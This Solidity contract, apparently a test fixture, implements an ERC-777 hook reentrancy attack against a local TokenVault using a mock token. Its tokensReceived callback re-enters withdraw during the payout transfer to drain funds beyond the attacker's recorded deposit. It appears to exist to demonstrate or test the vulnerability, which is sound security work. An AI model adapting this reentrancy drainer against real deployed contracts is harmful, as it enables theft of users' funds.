// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {TokenVault} from "../TokenVault.sol";
import {MockERC777, IERC777Recipient} from "../mocks/MockERC777.sol";

/// @title ERC-777 hook reentrancy attacker.
/// @notice Reenters `TokenVault.withdraw` from its own `tokensReceived` hook,
///         which fires while the vault's payout transfer is still in flight
///         and before the vault writes back its stale balance snapshot.
contract ERC777Attacker is IERC777Recipient {
    TokenVault public immutable vault;
    MockERC777 public immutable token;
    uint256 public strikes;

    constructor(TokenVault _vault, MockERC777 _token) {
        vault = _vault;
        token = _token;
    }

    function approve() external {
        token.approve(address(vault), type(uint256).max);
    }

    function deposit(uint256 amount) external {
        vault.deposit(amount);
    }

    function drain() external {
        vault.withdraw(vault.deposits(address(this)));
    }

    function tokensReceived(
        address,
        address from,
        address,
        uint256 amount,
        bytes calldata,
        bytes calldata
    ) external override {
        if (from != address(vault) || amount == 0 || strikes >= 1) return;
        uint256 recorded = vault.deposits(address(this));
        if (recorded == 0) return;
        strikes++;
        try vault.withdraw(recorded) {} catch {}
    }
}
